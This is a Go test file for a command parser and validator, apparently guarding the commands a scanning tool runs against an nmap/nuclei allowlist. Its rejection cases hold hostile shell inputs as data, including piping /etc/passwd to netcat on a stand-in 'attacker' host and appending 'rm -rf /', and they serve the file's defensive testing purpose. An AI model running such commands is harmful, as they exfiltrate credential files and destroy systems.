package commandguard

import (
	"errors"
	"reflect"
	"testing"
)

func TestParse_Quoting(t *testing.T) {
	cases := []struct {
		in   string
		want []string
	}{
		{`nmap -sV 10.0.0.1`, []string{"nmap", "-sV", "10.0.0.1"}},
		{`curl -H "Host: example.com" http://t/`, []string{"curl", "-H", "Host: example.com", "http://t/"}},
		{`sh -c 'echo hi'`, []string{"sh", "-c", "echo hi"}},
		{`tool --arg="a b"`, []string{"tool", "--arg=a b"}},
		{`tool a\ b`, []string{"tool", "a b"}},
		{`  spaced   out  `, []string{"spaced", "out"}},
	}
	for _, c := range cases {
		got, err := Parse(c.in)
		if err != nil {
			t.Fatalf("Parse(%q) error: %v", c.in, err)
		}
		if !reflect.DeepEqual(got, c.want) {
			t.Fatalf("Parse(%q) = %#v, want %#v", c.in, got, c.want)
		}
	}
}

func TestParse_UnterminatedQuotes(t *testing.T) {
	for _, in := range []string{`tool "unterminated`, `tool 'unterminated`, `tool trailing\`} {
		if _, err := Parse(in); err == nil {
			t.Fatalf("Parse(%q) expected error", in)
		}
	}
}

func TestValidate_RejectsShellOperators(t *testing.T) {
	bad := []string{
		`nmap -sV 10.0.0.1; rm -rf /`,
		`nmap -sV 10.0.0.1 && whoami`,
		`nmap -sV 10.0.0.1 || true`,
		`cat /etc/passwd | nc attacker 4444`,
		`nmap -oX /tmp/x > /etc/hosts`,
		"nmap `whoami`",
		`nmap $(whoami)`,
		`nmap ${HOME}`,
		`nmap --script (http-title)`,
		"nmap 10.0.0.1\nrm -rf /",
	}
	for _, in := range bad {
		if _, err := Validate(in, Options{}); err == nil {
			t.Fatalf("Validate(%q) expected rejection", in)
		}
	}
}

func TestValidate_AllowsQuotedOperators(t *testing.T) {
	// Operators that appear inside single quotes are literal and safe.
	got, err := Validate(`grep '|' file.txt`, Options{})
	if err != nil {
		t.Fatalf("unexpected rejection: %v", err)
	}
	if got.Program != "grep" {
		t.Fatalf("program = %q", got.Program)
	}
	got, err = Validate(`curl -d 'a=1&b=2' http://t/`, Options{})
	if err != nil {
		t.Fatalf("unexpected rejection: %v", err)
	}
	if got.Argv[2] != "a=1&b=2" {
		t.Fatalf("argv = %#v", got.Argv)
	}
}

func TestValidate_Allowlist(t *testing.T) {
	opts := Options{AllowedPrograms: []string{"nmap", "nuclei"}}
	if _, err := Validate(`nmap -sV 10.0.0.1`, opts); err != nil {
		t.Fatalf("nmap should be allowed: %v", err)
	}
	if _, err := Validate(`/usr/bin/nmap -sV 10.0.0.1`, opts); err != nil {
		t.Fatalf("path form should be allowed: %v", err)
	}
	_, err := Validate(`rm -rf /`, opts)
	var notAllowed *ErrNotAllowed
	if !errors.As(err, &notAllowed) {
		t.Fatalf("err = %v, want ErrNotAllowed", err)
	}
}

func TestValidate_Empty(t *testing.T) {
	var empty *ErrEmptyCommand
	if _, err := Validate("   ", Options{}); !errors.As(err, &empty) {
		t.Fatalf("err = %v, want ErrEmptyCommand", err)
	}
}

func TestValidate_AllowShellOperatorsOptOut(t *testing.T) {
	if _, err := Validate(`echo hi && echo bye`, Options{AllowShellOperators: true}); err != nil {
		t.Fatalf("opt-out should permit operators: %v", err)
	}
}

func TestValidate_ReturnsProgramAndArgv(t *testing.T) {
	res, err := Validate(`nuclei -u https://target -severity high`, Options{})
	if err != nil {
		t.Fatalf("validate: %v", err)
	}
	if res.Program != "nuclei" {
		t.Fatalf("program = %q", res.Program)
	}
	if res.Raw != `nuclei -u https://target -severity high` {
		t.Fatalf("raw = %q", res.Raw)
	}
	if len(res.Argv) != 5 {
		t.Fatalf("argv = %#v", res.Argv)
	}
}
